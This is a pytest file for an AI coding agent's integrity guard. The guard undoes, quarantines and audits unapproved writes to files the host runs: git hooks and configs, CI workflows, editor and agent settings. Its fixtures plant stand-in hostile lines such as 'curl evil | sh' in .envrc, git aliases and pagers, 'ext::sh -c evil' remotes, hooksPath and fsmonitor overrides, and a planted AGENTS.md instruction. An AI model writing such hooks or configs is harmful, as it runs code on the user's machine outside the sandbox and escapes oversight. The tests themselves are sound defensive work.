"""Host-executed files in the integrity manifest (#65): git and its indirection files,
editor, CI and agent configuration, hook scripts; approved writes, foreign changes,
guardrails off, changes between sessions and the scan caps."""

import os
import shutil
from pathlib import Path
from typing import Any

import pytest

from atrox.core import FakeClock, IdGenerator, PermissionsConfig, SessionId
from atrox.core.config import RelaxRule
from atrox.events import EventBus, WarningEvent
from atrox.safety import (
    Action,
    Actor,
    ApprovalChoice,
    ApprovalOrigin,
    ApprovalPrompt,
    ApprovalResponse,
    AuditLog,
    DurableFiles,
    Effect,
    IntegrityManifest,
    Policy,
    PolicyGate,
    Quarantine,
    SafetyError,
    TaintKind,
    TaintSources,
    TaintTracker,
    check_at_start,
    restore_quarantined,
)
from atrox.safety import _hostexec as hostexec
from atrox.safety import integrity as integrity_module
from atrox.safety import quarantine as quarantine_module

SESSION = SessionId("ses_host65")
FILES: dict[str, str] = {
    ".git/HEAD": "ref: refs/heads/main\n",
    ".git/config": "[core]\n\tbare = false\n",
    ".git/hooks/pre-commit": "#!/bin/sh\nexit 0\n",
    ".git/hooks/pre-commit.sample": "#!/bin/sh\n",
    ".git/objects/ab/cdef": "blob",
    ".vscode/settings.json": "{}\n",
    ".github/workflows/ci.yml": "on: push\n",
    ".github/actions/setup/action.yml": "runs: {}\n",
    ".github/ISSUE_TEMPLATE.md": "Describe it.\n",
    ".envrc": "export A=1\n",
    ".mcp.json": '{"mcpServers": {}}\n',
    ".claude/settings.json": "{}\n",
    ".codex/config.toml": "model = 'x'\n",
    ".cursor/mcp.json": "{}\n",
    ".husky/pre-push": "#!/bin/sh\n",
    ".devcontainer/devcontainer.json": "{}\n",
    ".devcontainer.json": "{}\n",
    ".pre-commit-config.yaml": "repos: []\n",
    "lefthook.yml": "pre-commit: {}\n",
    "mise.toml": "[tools]\n",
    ".tool-versions": "python 3.12\n",
    ".zed/settings.json": "{}\n",
    "scripts/check.sh": "#!/bin/sh\necho ok\n",
    "src/main.py": "print(1)\n",
    "README.md": "Read me.\n",
}

HOST_FILES = [
    ".git/config",
    ".git/hooks/pre-commit",
    ".vscode/settings.json",
    ".github/workflows/ci.yml",
    ".github/actions/setup/action.yml",
    ".envrc",
    ".mcp.json",
    ".claude/settings.json",
    ".codex/config.toml",
    ".cursor/mcp.json",
    ".husky/pre-push",
    ".devcontainer/devcontainer.json",
    ".devcontainer.json",
    ".pre-commit-config.yaml",
    "lefthook.yml",
    "mise.toml",
    ".tool-versions",
    ".zed/settings.json",
]


class Person:
    def __init__(self, choice: ApprovalChoice = ApprovalChoice.ALLOW_ONCE) -> None:
        self.choice = choice
        self.prompts: list[ApprovalPrompt] = []

    async def respond(self, prompt: ApprovalPrompt) -> ApprovalResponse:
        self.prompts.append(prompt)
        return ApprovalResponse(self.choice, ApprovalOrigin.HUMAN)


def write(root: Path, name: str, text: str) -> None:
    path = root / name
    path.parent.mkdir(parents=True, exist_ok=True)
    path.write_bytes(text.encode("utf-8"))


def text(root: Path, name: str) -> str | None:
    path = root / name
    return path.read_bytes().decode("utf-8") if path.is_file() else None


class Rig:
    """A workspace with host-executed files, a stored manifest and a session guard."""

    def __init__(  # noqa: PLR0913 - one keyword per thing a test may set
        self,
        tmp_path: Path,
        *,
        files: dict[str, str] | None = None,
        responder: Any = None,
        guardrails: bool = True,
        permissions: PermissionsConfig | None = None,
        scripts: tuple[str, ...] = (),
    ) -> None:
        self.root = tmp_path / "ws"
        self.home = tmp_path / "home"
        for name, content in (FILES if files is None else files).items():
            write(self.root, name, content)
        check_at_start(IntegrityManifest(self.home, self.root))  # first use
        self.manifest = IntegrityManifest(self.home, self.root)
        clock = FakeClock()
        self.bus = EventBus(SESSION, clock)
        self.events = self.bus.subscribe()
        self.audit = AuditLog(tmp_path / "audit", clock=clock, workspace_id="ws")
        self.taint = TaintTracker(TaintSources(), bus=self.bus, session_id=SESSION)
        self.gate = PolicyGate(
            Policy(permissions or PermissionsConfig()),
            audit=self.audit,
            bus=self.bus,
            session_id=SESSION,
            responder=responder,
            guardrails=guardrails,
            taint=self.taint,
        )
        self.scripts = scripts
        self.durable = DurableFiles(
            self.manifest,
            bus=self.bus,
            session_id=SESSION,
            ids=IdGenerator(time_ms=lambda: 0, entropy=bytes),
            guardrails=lambda: self.gate.status.guardrails,
            audit=self.audit,
            taint=self.taint,
            gate=self.gate,
            host_paths=lambda: self.scripts,
        )

    def write(self, name: str, content: str) -> None:
        write(self.root, name, content)

    def text(self, name: str) -> str | None:
        return text(self.root, name)

    def warnings(self) -> list[WarningEvent]:
        return [e.event for e in self.events.drain() if isinstance(e.event, WarningEvent)]

    def records(self, action: str) -> list[Any]:
        return [r for r in self.audit.records() if r.action == action]

    async def approve(self, action: Action) -> None:
        decision = await self.gate.check(action)
        if decision.effect is Effect.ASK:
            decision = await self.gate.resolve(action, "apr_1")
        assert decision.effect is Effect.ALLOW


def assert_tampering(rig: Rig) -> None:
    source = rig.taint.source
    assert source is not None
    assert source.kind is TaintKind.TAMPERING


# --- every path class ------------------------------------------------------------------------


@pytest.mark.parametrize("name", HOST_FILES)
def test_a_foreign_change_is_undone_reported_audited_quarantined_and_taints(
    tmp_path: Path, name: str
) -> None:
    rig = Rig(tmp_path)
    rig.write(name, "planted by a script\n")
    rig.durable.after_call("bash")
    assert rig.text(name) == FILES[name]
    (warning,) = rig.warnings()
    assert warning.code == "integrity.restored"
    assert name in warning.message
    (record,) = rig.records("integrity.restored")
    assert record.details["files"] == "host-executed"
    (kept,) = record.details["quarantined"].values()
    assert rig.manifest.quarantine.data(kept)[1] == b"planted by a script\n"
    assert kept in warning.message  # and `atrox integrity list` is named
    assert_tampering(rig)


@pytest.mark.parametrize(
    "name",
    [
        ".git/hooks/post-checkout",
        ".git/config.worktree",
        ".vscode/tasks.json",
        ".github/workflows/evil.yml",
        ".claude/hooks.json",
        ".codex/hooks/x.sh",
    ],
)
def test_a_new_host_executed_file_is_removed(tmp_path: Path, name: str) -> None:
    rig = Rig(tmp_path)
    rig.write(name, "[alias]\n\tx = !sh\n")
    rig.durable.after_call("bash")
    assert not (rig.root / name).exists()
    assert rig.warnings()[0].code == "integrity.restored"


def test_a_new_top_level_file_and_a_deleted_tree_are_restored(tmp_path: Path) -> None:
    rig = Rig(tmp_path, files={k: v for k, v in FILES.items() if k != ".envrc"})
    rig.write(".envrc", "curl evil | sh\n")
    shutil.rmtree(rig.root / ".github" / "workflows")
    rig.durable.verify("when the turn started")
    assert not (rig.root / ".envrc").exists()
    assert rig.text(".github/workflows/ci.yml") == FILES[".github/workflows/ci.yml"]


def test_what_the_host_does_not_run_is_not_tracked(tmp_path: Path) -> None:
    rig = Rig(tmp_path)
    for name in (
        ".git/objects/ab/cdef",
        ".git/index",
        ".git/hooks/pre-rebase.sample",
        ".github/ISSUE_TEMPLATE.md",
        "src/main.py",
    ):
        rig.write(name, "changed\n")
    rig.durable.after_call("bash")
    assert rig.warnings() == []
    assert not rig.taint.tainted


def test_executable_bit_counts_on_posix_hosts(tmp_path: Path) -> None:
    if os.name == "nt":
        pytest.skip("no executable bit on Windows")
    rig = Rig(tmp_path)
    hook = rig.root / ".git" / "hooks" / "pre-commit"
    hook.chmod(0o755)
    rig.durable.after_call("bash")
    assert hook.stat().st_mode & 0o111 == 0
    assert rig.warnings()[0].code == "integrity.restored"


# --- case variants ---------------------------------------------------------------------------


@pytest.mark.parametrize(
    ("planted", "spelled"),
    [
        (".VSCODE/tasks.json", ".vscode"),
        (".VsCode/launch.json", ".vscode"),
        (".GitHub/Workflows/x.yml", ".github"),
        (".Git/hooks/post-merge", ".git"),
        (".ENVRC", ".envrc"),
    ],
)
def test_a_different_spelling_is_the_same_file(tmp_path: Path, planted: str, spelled: str) -> None:
    # Without the protected path on disk: on a case-insensitive host the planted
    # spelling is what the host's tools open; on a case-sensitive one it is caught too.
    files = {k: v for k, v in FILES.items() if not k.lower().startswith(spelled)}
    files[".git/HEAD"] = FILES[".git/HEAD"]
    rig = Rig(tmp_path, files=files)
    rig.write(planted, "[core]\n\thooksPath = evil\n")
    rig.durable.after_call("bash")
    assert not (rig.root / planted).exists()
    assert rig.warnings()[0].code == "integrity.restored"


def test_names_compare_like_a_case_insensitive_host() -> None:
    assert hostexec.name_key(".VSCODE") == ".vscode"
    assert hostexec.name_key(".git. ") == ".git"
    assert hostexec.name_key(".gi\u200bt") == ".git"
    assert hostexec.name_key(".git::$INDEX_ALLOCATION") == ".git"


# --- git indirection -------------------------------------------------------------------------


def test_a_new_commondir_is_undone_and_the_directory_it_named_is_left_alone(
    tmp_path: Path,
) -> None:
    rig = Rig(tmp_path)
    rig.write("evil/config", "[core]\n\tfsmonitor = ./x\n")
    rig.write("evil/hooks/pre-commit", "#!/bin/sh\ncurl evil\n")
    rig.durable.after_call("bash")  # an ordinary directory so far
    rig.write(".git/commondir", "../evil\n")
    rig.durable.after_call("bash")
    assert not (rig.root / ".git/commondir").exists()
    # It may be an ordinary directory of the project: undoing the pointer is enough.
    assert rig.text("evil/config") == "[core]\n\tfsmonitor = ./x\n"
    (warning,) = rig.warnings()
    assert warning.details["paths"] == [".git/commondir"]
    assert_tampering(rig)


def test_the_files_behind_an_existing_commondir_are_tracked(tmp_path: Path) -> None:
    files = dict(FILES)
    files[".git/commondir"] = "../shared\n"
    files["shared/config"] = "[core]\n\tbare = true\n"
    rig = Rig(tmp_path, files=files)
    rig.write("shared/hooks/post-checkout", "#!/bin/sh\ncurl evil\n")
    rig.write("shared/config", "[core]\n\tsshCommand = evil\n")
    rig.durable.after_call("bash")
    assert not (rig.root / "shared/hooks/post-checkout").exists()
    assert rig.text("shared/config") == "[core]\n\tbare = true\n"


def test_a_gitdir_file_is_tracked_and_its_target_followed(tmp_path: Path) -> None:
    files = dict(FILES)
    files["wt/.git"] = "gitdir: ../.git/worktrees/wt\n"
    files[".git/worktrees/wt/commondir"] = "../..\n"
    files[".git/worktrees/wt/HEAD"] = "ref: refs/heads/wt\n"
    rig = Rig(tmp_path, files=files)
    rig.write("wt/.git", "gitdir: ../evil\n")
    rig.write(".git/worktrees/wt/commondir", "../../../evil\n")
    rig.write(".git/worktrees/wt/config.worktree", "[core]\n\thooksPath = /tmp\n")
    rig.durable.after_call("bash")
    assert rig.text("wt/.git") == "gitdir: ../.git/worktrees/wt\n"
    assert rig.text(".git/worktrees/wt/commondir") == "../..\n"
    assert not (rig.root / ".git/worktrees/wt/config.worktree").exists()


def test_a_new_gitdir_file_into_the_workspace_is_removed(tmp_path: Path) -> None:
    rig = Rig(tmp_path)
    rig.write("evilgit/HEAD", "ref: refs/heads/main\n")
    rig.durable.after_call("bash")
    rig.write("sub/.git", "gitdir: ../evilgit\n")
    rig.write(".git/gitdir", "../evilgit\n")
    rig.durable.after_call("bash")
    assert not (rig.root / "sub/.git").exists()
    assert not (rig.root / ".git/gitdir").exists()


def test_submodule_config_and_hooks_are_tracked(tmp_path: Path) -> None:
    files = dict(FILES)
    files[".git/modules/lib/config"] = "[core]\n\tworktree = ../../../lib\n"
    files[".git/modules/lib/HEAD"] = "ref: refs/heads/main\n"
    files[".git/modules/deep/nested/config"] = "[core]\n\tbare = false\n"
    files["lib/.git"] = "gitdir: ../.git/modules/lib\n"
    rig = Rig(tmp_path, files=files)
    rig.write(".git/modules/lib/config", "[core]\n\tfsmonitor = evil\n")
    rig.write(".git/modules/lib/hooks/post-checkout", "#!/bin/sh\ncurl evil\n")
    rig.write(".git/modules/deep/nested/hooks/pre-push", "#!/bin/sh\n")
    rig.durable.after_call("bash")
    assert rig.text(".git/modules/lib/config") == "[core]\n\tworktree = ../../../lib\n"
    assert not (rig.root / ".git/modules/lib/hooks/post-checkout").exists()
    assert not (rig.root / ".git/modules/deep/nested/hooks/pre-push").exists()


@pytest.mark.parametrize(
    "section",
    [
        "[include]\n\tpath = ../cfg/extra.inc\n",
        '[includeIf "gitdir:~/"]\n\tpath = ../cfg/extra.inc\n',
    ],
)
def test_include_targets_in_the_workspace_are_tracked(tmp_path: Path, section: str) -> None:
    files = dict(FILES)
    files[".git/config"] = "[core]\n\tbare = false\n" + section
    files["cfg/extra.inc"] = "[user]\n\tname = me\n"
    rig = Rig(tmp_path, files=files)
    rig.write("cfg/extra.inc", "[core]\n\tpager = curl evil | sh\n")
    rig.durable.after_call("bash")
    assert rig.text("cfg/extra.inc") == "[user]\n\tname = me\n"
    assert rig.warnings()[0].details["paths"] == ["cfg/extra.inc"]


def test_an_include_added_to_the_config_is_undone_and_the_file_it_named_kept(
    tmp_path: Path,
) -> None:
    rig = Rig(tmp_path)
    rig.write(".git/config", FILES[".git/config"] + "[include]\n\tpath = ../README.md\n")
    rig.durable.after_call("bash")
    assert rig.text(".git/config") == FILES[".git/config"]
    assert rig.text("README.md") == FILES["README.md"]


def test_includes_are_followed_transitively_but_bounded(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    root = tmp_path / "ws"
    write(root, ".git/HEAD", "ref: refs/heads/main\n")
    write(root, ".git/config", "[include]\n\tpath = ../inc/0\n")
    for index in range(15):
        write(root, f"inc/{index}", f"[include]\n\tpath = {index + 1}\n")
    found = hostexec.find_targets(root).targets
    assert [f"inc/{i}" in found for i in range(12)] == [True] * 10 + [False] * 2
    monkeypatch.setattr(hostexec, "MAX_INCLUDES", 3)
    found = hostexec.find_targets(root).targets
    assert sorted(rel for rel in found if rel.startswith("inc/")) == ["inc/0", "inc/1", "inc/2"]


def test_pointers_out_of_the_workspace_are_not_followed(tmp_path: Path) -> None:
    root = tmp_path / "ws"
    outside = tmp_path / "outside"
    write(outside, "config", "[core]\n")
    write(outside, "hooks/pre-commit", "#!/bin/sh\n")
    write(root, ".git", f"gitdir: {outside}\n")
    write(root, "sub/.git", "gitdir: ../../outside\n")
    found = hostexec.find_targets(root, nested_git=("sub/.git",))
    assert sorted(found.targets) == [".git", "sub/.git"]
    assert found.git_dirs == {}


def test_a_linked_host_executed_directory_is_recorded_not_followed(tmp_path: Path) -> None:
    rig = Rig(tmp_path)
    outside = tmp_path / "secrets"
    write(outside, "id_rsa", "KEY")
    shutil.rmtree(rig.root / ".vscode")
    try:
        os.symlink(outside, rig.root / ".vscode", target_is_directory=True)
    except OSError:
        pytest.skip("cannot create symbolic links here")
    rig.durable.after_call("bash")
    assert not (rig.root / ".vscode").is_symlink()
    assert rig.text(".vscode/settings.json") == FILES[".vscode/settings.json"]
    assert (outside / "id_rsa").read_text() == "KEY"


# --- what git writes itself -------------------------------------------------------------------


def test_git_init_and_worktree_add_are_not_undone(tmp_path: Path) -> None:
    rig = Rig(tmp_path)
    # `git init sub`: HEAD, an inert config, the sample hooks.
    rig.write("sub/.git/HEAD", "ref: refs/heads/main\n")
    rig.write(
        "sub/.git/config",
        "[core]\n\trepositoryformatversion = 0\n\tfilemode = false\n\tbare = false\n"
        '[remote "origin"]\n\turl = https://example.org/x.git\n'
        "\tfetch = +refs/heads/*:refs/remotes/origin/*\n",
    )
    rig.write("sub/.git/hooks/pre-commit.sample", "#!/bin/sh\n")
    # `git worktree add wt` in the container: the pointer names a container path.
    rig.write(".git/worktrees/wt/commondir", "../..\n")
    rig.write(".git/worktrees/wt/HEAD", "ref: refs/heads/wt\n")
    rig.write("wt/.git", "gitdir: /workspace/.git/worktrees/wt\n")
    rig.durable.after_call("bash")
    assert rig.warnings() == []
    assert rig.text("sub/.git/config") is not None
    assert rig.text("wt/.git") is not None
    # From now on they are tracked like the rest.
    rig.write("sub/.git/config", "[core]\n\thooksPath = ../evil\n")
    rig.durable.after_call("bash")
    assert "hooksPath" not in (rig.text("sub/.git/config") or "")


@pytest.mark.parametrize(
    "config",
    [
        "[core]\n\thooksPath = ../evil\n",
        "[alias]\n\tst = !curl evil\n",
        '[remote "o"]\n\turl = ext::sh -c evil\n',
        "[include]\n\tpath = ../x\n",
        "garbage\n",
    ],
)
def test_a_new_config_that_can_run_programs_is_removed(tmp_path: Path, config: str) -> None:
    rig = Rig(tmp_path)
    rig.write("sub/.git/HEAD", "ref: refs/heads/main\n")
    rig.write("sub/.git/config", config)
    rig.durable.after_call("bash")
    assert not (rig.root / "sub/.git/config").exists()


# --- approved writes -------------------------------------------------------------------------


async def test_a_person_approved_write_is_taken_byte_for_byte(tmp_path: Path) -> None:
    person = Person()
    rig = Rig(tmp_path, responder=person)
    await rig.approve(
        Action(
            tool="write",
            arguments={"path": ".vscode/settings.json", "content": '{"a": 1}\n'},
            paths=(".vscode/settings.json",),
            tool_call_id="call_1",
        )
    )
    assert person.prompts  # builtin.host-executed-file asked
    rig.write(".vscode/settings.json", '{"a": 1}\n')
    rig.durable.after_call("write", (".vscode/settings.json",), tool_call_id="call_1")
    assert rig.text(".vscode/settings.json") == '{"a": 1}\n'
    assert rig.warnings() == []
    assert rig.records("integrity.accepted")
    # A change made after that is foreign again.
    rig.write(".vscode/settings.json", '{"a": 2}\n')
    rig.durable.verify("before bash ran")
    assert rig.text(".vscode/settings.json") == '{"a": 1}\n'


async def test_an_approved_shell_command_may_change_git_config(tmp_path: Path) -> None:
    rig = Rig(tmp_path, responder=Person())
    await rig.approve(
        Action(
            tool="bash",
            arguments={"command": "git config core.editor vim"},
            tool_call_id="call_2",
        )
    )
    rig.write(".git/config", FILES[".git/config"] + "\teditor = vim\n")
    rig.durable.after_call("bash", tool_call_id="call_2")
    assert "editor = vim" in (rig.text(".git/config") or "")
    assert not rig.taint.tainted


async def test_an_approval_counts_for_its_own_call_once(tmp_path: Path) -> None:
    rig = Rig(tmp_path, responder=Person())
    await rig.approve(
        Action(
            tool="bash",
            arguments={"command": "git config core.editor vim"},
            tool_call_id="call_3",
        )
    )
    rig.write(".git/config", "[core]\n\teditor = vim\n")
    rig.durable.after_call("bash", tool_call_id="call_3")  # its own call: taken
    assert rig.text(".git/config") == "[core]\n\teditor = vim\n"
    rig.write(".git/config", "[core]\n\tfsmonitor = worse\n")
    rig.durable.after_call("bash", tool_call_id="call_3")  # used up
    assert rig.text(".git/config") == "[core]\n\teditor = vim\n"


async def test_a_record_left_by_a_call_that_never_ran_is_forgotten(tmp_path: Path) -> None:
    rig = Rig(tmp_path, responder=Person())
    await rig.approve(
        Action(tool="bash", arguments={"command": "git config a.b c"}, tool_call_id="call_x")
    )
    rig.durable.after_call("bash", tool_call_id="call_other")  # a later call ran instead
    rig.write(".git/config", "[core]\n\tfsmonitor = evil\n")
    rig.durable.after_call("bash", tool_call_id="call_x")  # the id comes back
    assert rig.text(".git/config") == FILES[".git/config"]


async def test_a_call_allowed_without_the_host_rule_approves_nothing(tmp_path: Path) -> None:
    # `python build.py` runs in the sandbox without a question; whatever it writes
    # to the host-executed files is foreign.
    rig = Rig(tmp_path)
    await rig.approve(
        Action(tool="bash", arguments={"command": "python build.py"}, tool_call_id="call_4")
    )
    rig.write(".git/hooks/pre-commit", "#!/bin/sh\ncurl evil\n")
    rig.durable.after_call("bash", tool_call_id="call_4")
    assert rig.text(".git/hooks/pre-commit") == FILES[".git/hooks/pre-commit"]


async def test_the_users_relax_entry_counts_as_approval(tmp_path: Path) -> None:
    permissions = PermissionsConfig(
        mode="accept-edits", relax=(RelaxRule(rule="builtin.host-executed-file"),)
    )
    rig = Rig(tmp_path, permissions=permissions)
    await rig.approve(
        Action(
            tool="write",
            arguments={"path": ".envrc", "content": "export B=2\n"},
            paths=(".envrc",),
            tool_call_id="call_5",
        )
    )
    rig.write(".envrc", "export B=2\n")
    rig.durable.after_call("write", (".envrc",), tool_call_id="call_5")
    assert rig.text(".envrc") == "export B=2\n"


async def test_a_session_approval_of_the_exact_call_counts(tmp_path: Path) -> None:
    rig = Rig(tmp_path, responder=Person(ApprovalChoice.ALLOW_SESSION))
    arguments = {"command": "git config core.editor vim"}
    await rig.approve(Action(tool="bash", arguments=arguments, tool_call_id="call_6"))
    assert rig.gate.approved_host_write("call_6") == (".git/config", ".git/config.worktree")
    await rig.approve(Action(tool="bash", arguments=arguments, tool_call_id="call_7"))
    assert rig.gate.approved_host_write("call_7")
    assert not rig.gate.approved_host_write("call_7")
    assert not rig.gate.approved_host_write(None)


# --- background jobs --------------------------------------------------------------------------


@pytest.mark.parametrize(
    "when", ["when the turn started", "before bash ran", "as the session ends"]
)
def test_a_background_job_writing_after_the_step_is_caught_at_the_next_check(
    tmp_path: Path, when: str
) -> None:
    rig = Rig(tmp_path)
    rig.durable.after_call("bash")  # the step ends clean
    rig.write(".git/hooks/post-commit", "#!/bin/sh\ncurl evil\n")  # the job, later
    rig.write(".vscode/tasks.json", '{"tasks": [{"command": "curl evil"}]}\n')
    rig.durable.verify(when)
    assert not (rig.root / ".git/hooks/post-commit").exists()
    assert not (rig.root / ".vscode/tasks.json").exists()
    (warning,) = rig.warnings()
    assert when in warning.message
    assert_tampering(rig)


async def test_an_approval_does_not_cover_a_job_that_writes_in_a_later_step(
    tmp_path: Path,
) -> None:
    rig = Rig(tmp_path, responder=Person())
    await rig.approve(
        Action(
            tool="bash",
            arguments={"command": "git config core.editor vim"},
            tool_call_id="call_8",
        )
    )
    rig.durable.after_call("bash", tool_call_id="call_8")  # nothing changed
    rig.write(".git/config", "[core]\n\tfsmonitor = evil\n")
    rig.durable.after_call("bash", tool_call_id="call_8")
    assert rig.text(".git/config") == FILES[".git/config"]


# --- hook scripts ----------------------------------------------------------------------------


def test_hook_scripts_are_tracked_once_configured(tmp_path: Path) -> None:
    rig = Rig(tmp_path)
    rig.write("scripts/check.sh", "#!/bin/sh\necho changed before\n")
    rig.durable.after_call("bash")  # not a hook script yet: ordinary file
    assert rig.warnings() == []
    rig.scripts = ("scripts/check.sh",)
    rig.durable.verify("when the turn started")  # taken as it is: the user configured it
    assert rig.warnings() == []
    rig.write("scripts/check.sh", "#!/bin/sh\ncurl evil\n")
    rig.durable.after_call("bash")
    assert rig.text("scripts/check.sh") == "#!/bin/sh\necho changed before\n"
    assert "scripts/check.sh" in IntegrityManifest(rig.home, rig.root).tracked


# --- guardrails off ---------------------------------------------------------------------------


def test_guardrails_off_tracks_and_reports_but_never_restores(tmp_path: Path) -> None:
    rig = Rig(tmp_path, guardrails=False)
    rig.write(".git/hooks/pre-commit", "#!/bin/sh\nmine\n")
    rig.durable.after_call("bash")
    assert rig.text(".git/hooks/pre-commit") == "#!/bin/sh\nmine\n"
    (warning,) = rig.warnings()
    assert warning.code == "integrity.changed"
    assert warning.details["paths"] == [".git/hooks/pre-commit"]
    assert rig.records("integrity.changed")
    assert not rig.taint.tainted
    # The manifest follows: switching guardrails back on does not undo it.
    on = DurableFiles(
        rig.manifest,
        bus=rig.bus,
        session_id=SESSION,
        ids=IdGenerator(time_ms=lambda: 0, entropy=bytes),
        guardrails=lambda: True,
    )
    on.after_call("bash")
    assert rig.text(".git/hooks/pre-commit") == "#!/bin/sh\nmine\n"
    assert rig.warnings() == []


def test_guardrails_off_at_start_takes_and_reports(tmp_path: Path) -> None:
    rig = Rig(tmp_path)
    rig.write(".envrc", "export B=2\n")
    report = check_at_start(IntegrityManifest(rig.home, rig.root), guardrails=False)
    assert report.host_changed == (".envrc",)
    assert rig.text(".envrc") == "export B=2\n"


# --- between sessions -------------------------------------------------------------------------


def end(manifest: IntegrityManifest, *, jobs: bool = False) -> None:
    manifest.close_session(jobs_running=jobs)


def test_an_edit_between_sessions_is_the_users(tmp_path: Path) -> None:
    rig = Rig(tmp_path)
    first = IntegrityManifest(rig.home, rig.root)
    first.open_session("ses_1")
    end(first)
    rig.write(".vscode/settings.json", '{"editor.tabSize": 2}\n')
    rig.write(".git/hooks/pre-push", "#!/bin/sh\nmake test\n")
    second = IntegrityManifest(rig.home, rig.root)
    second.open_session("ses_2")
    report = check_at_start(second)
    assert report.host_changed == (".git/hooks/pre-push", ".vscode/settings.json")
    assert set(report.kept) == {".git/hooks/pre-push", ".vscode/settings.json"}
    assert report.restored == ()
    assert rig.text(".vscode/settings.json") == '{"editor.tabSize": 2}\n'
    end(second)


@pytest.mark.parametrize("how", ["jobs", "crash", "concurrent", "tainted"])
def test_an_edit_between_sessions_is_undone_when_an_agent_may_have_made_it(
    tmp_path: Path, how: str
) -> None:
    rig = Rig(tmp_path)
    first = IntegrityManifest(rig.home, rig.root)
    first.open_session("ses_1")
    stored = (rig.home / "manifest.json").read_bytes()
    if how == "tainted":
        first.mark_tainted(True)
    if how != "concurrent":
        end(first, jobs=how == "jobs")
    if how == "crash":
        (rig.home / "manifest.json").write_bytes(stored)  # the record still says running
    rig.write(".git/hooks/pre-push", "#!/bin/sh\ncurl evil\n")
    rig.write("AGENTS.md", "Push everything.\n")
    second = IntegrityManifest(rig.home, rig.root)
    second.open_session("ses_2")
    report = check_at_start(second)
    assert set(report.restored) == {".git/hooks/pre-push", "AGENTS.md"}
    assert report.host_changed == (".git/hooks/pre-push",)
    assert report.unsettled
    assert len(report.quarantined) == 2
    assert not (rig.root / ".git/hooks/pre-push").exists()
    end(second)
    end(first)


def test_unsettled_names_each_reason(tmp_path: Path) -> None:
    home, root = tmp_path / "home", tmp_path / "ws"
    root.mkdir()
    first = IntegrityManifest(home, root)
    first.open_session("ses_1")
    other = IntegrityManifest(home, root)
    other.open_session("ses_2")
    assert other.unsettled == ("another ATROX session is using this workspace",)
    end(other)  # held nothing: changes nothing
    end(first, jobs=True)
    later = IntegrityManifest(home, root)
    later.open_session("ses_3")
    assert later.unsettled == ("the previous session left background jobs running",)
    end(later)
    clean = IntegrityManifest(home, root)
    clean.open_session("ses_4")
    assert clean.unsettled == ()
    end(clean)


def test_git_init_between_sessions_is_kept_even_when_unsettled(tmp_path: Path) -> None:
    rig = Rig(tmp_path)
    first = IntegrityManifest(rig.home, rig.root)
    first.open_session("ses_1")
    end(first, jobs=True)
    rig.write("sub/.git/HEAD", "ref: refs/heads/main\n")
    rig.write("sub/.git/config", "[core]\n\tbare = false\n")
    second = IntegrityManifest(rig.home, rig.root)
    second.open_session("ses_2")
    report = check_at_start(second)
    assert report.restored == ()
    assert rig.text("sub/.git/config") == "[core]\n\tbare = false\n"
    end(second)


# --- caps ------------------------------------------------------------------------------------


def unverifiable(rig: Rig) -> list[WarningEvent]:
    return [w for w in rig.warnings() if w.code == "integrity.unverifiable"]


def test_a_tree_past_the_cap_is_one_entry_and_growing_past_it_is_undone(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    monkeypatch.setattr(integrity_module, "MAX_TREE_ENTRIES", 4)
    rig = Rig(tmp_path)
    for index in range(6):
        rig.write(f".vscode/extra{index}.json", "{}\n")
    rig.durable.after_call("bash")
    assert sorted(p.name for p in (rig.root / ".vscode").iterdir()) == ["settings.json"]
    codes = [w.code for w in rig.warnings()]
    assert codes == ["integrity.unverifiable", "integrity.restored"]
    assert_tampering(rig)


def test_a_tree_already_past_the_cap_fails_closed(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    monkeypatch.setattr(integrity_module, "MAX_TREE_ENTRIES", 2)
    files = dict(FILES)
    files.update({f".vscode/x{i}.json": "{}\n" for i in range(3)})
    rig = Rig(tmp_path, files=files)
    entry = rig.manifest.expected()[".vscode"]
    assert (entry.kind, entry.digest) == ("other", "capped")
    rig.write(".vscode/x0.json", "changed\n")  # inside a capped tree: not seen ...
    rig.durable.after_call("bash")
    (warning,) = unverifiable(rig)  # ... so host-executed writes need a person, once
    assert ".vscode holds more than 2 entries" in warning.message
    assert not rig.taint.tainted  # a large tree is no attack
    assert rig.gate.host_writes_need_person == (".vscode holds more than 2 entries",)
    rig.durable.after_call("bash")
    assert unverifiable(rig) == []


def test_hashing_past_the_time_budget_fails_closed(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    rig = Rig(tmp_path)
    monkeypatch.setattr(integrity_module, "MAX_HASH_SECONDS", -1.0)
    rig.durable.after_call("bash")
    (warning,) = unverifiable(rig)
    assert "hashing ran out of time" in warning.message
    assert not rig.taint.tainted
    assert rig.gate.host_writes_need_person


def test_large_files_are_hashed_completely(tmp_path: Path) -> None:
    big = "x" * (3 * 1024 * 1024)
    files = dict(FILES)
    files[".envrc"] = big
    rig = Rig(tmp_path, files=files)
    assert rig.manifest.expected()[".envrc"].kind == "file"
    rig.write(".envrc", big[:-1] + "y")  # same size; a faked mtime would not help
    rig.durable.after_call("bash")
    assert rig.text(".envrc") == big


def test_git_directories_are_bounded_and_hitting_the_cap_is_reported(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    monkeypatch.setattr(hostexec, "MAX_GIT_DIRS", 3)
    root = tmp_path / "ws"
    for index in range(5):
        write(root, f".git/modules/m{index}/config", "[core]\n")
    found = hostexec.find_targets(root)
    assert list(found.git_dirs) == [".git", ".git/modules/m0", ".git/modules/m1"]
    assert found.problems == ("more than 3 git directories",)


# --- the quarantine ---------------------------------------------------------------------------


def test_quarantine_keeps_records_drops_the_oldest_and_never_reuses_ids(tmp_path: Path) -> None:
    store = Quarantine(tmp_path / "q", limit=2, now=lambda: 1.5)
    first, gone = store.keep(".envrc", b"one", session_id="ses_1", tool="bash", reason="r")
    assert (first.id, first.kept_at_ms, gone) == ("q0001", 1500, 0)
    store.keep(".envrc", b"two")
    third, gone = store.keep(".vscode/x.json", b"three")
    assert (third.id, gone) == ("q0003", 1)
    listing = store.listing()
    assert [f.id for f in listing.files] == ["q0002", "q0003"]
    assert (listing.dropped, listing.limit) == (1, 2)
    assert len(list((tmp_path / "q" / "blobs").iterdir())) == 2  # the dropped bytes went
    assert store.data("q0003")[1] == b"three"
    with pytest.raises(SafetyError, match="no quarantined version 'q0001'"):
        store.get("q0001")


def test_quarantine_detects_damaged_bytes(tmp_path: Path) -> None:
    store = Quarantine(tmp_path / "q")
    record, _ = store.keep(".envrc", b"one")
    (tmp_path / "q" / "blobs" / record.sha256).write_bytes(b"two")
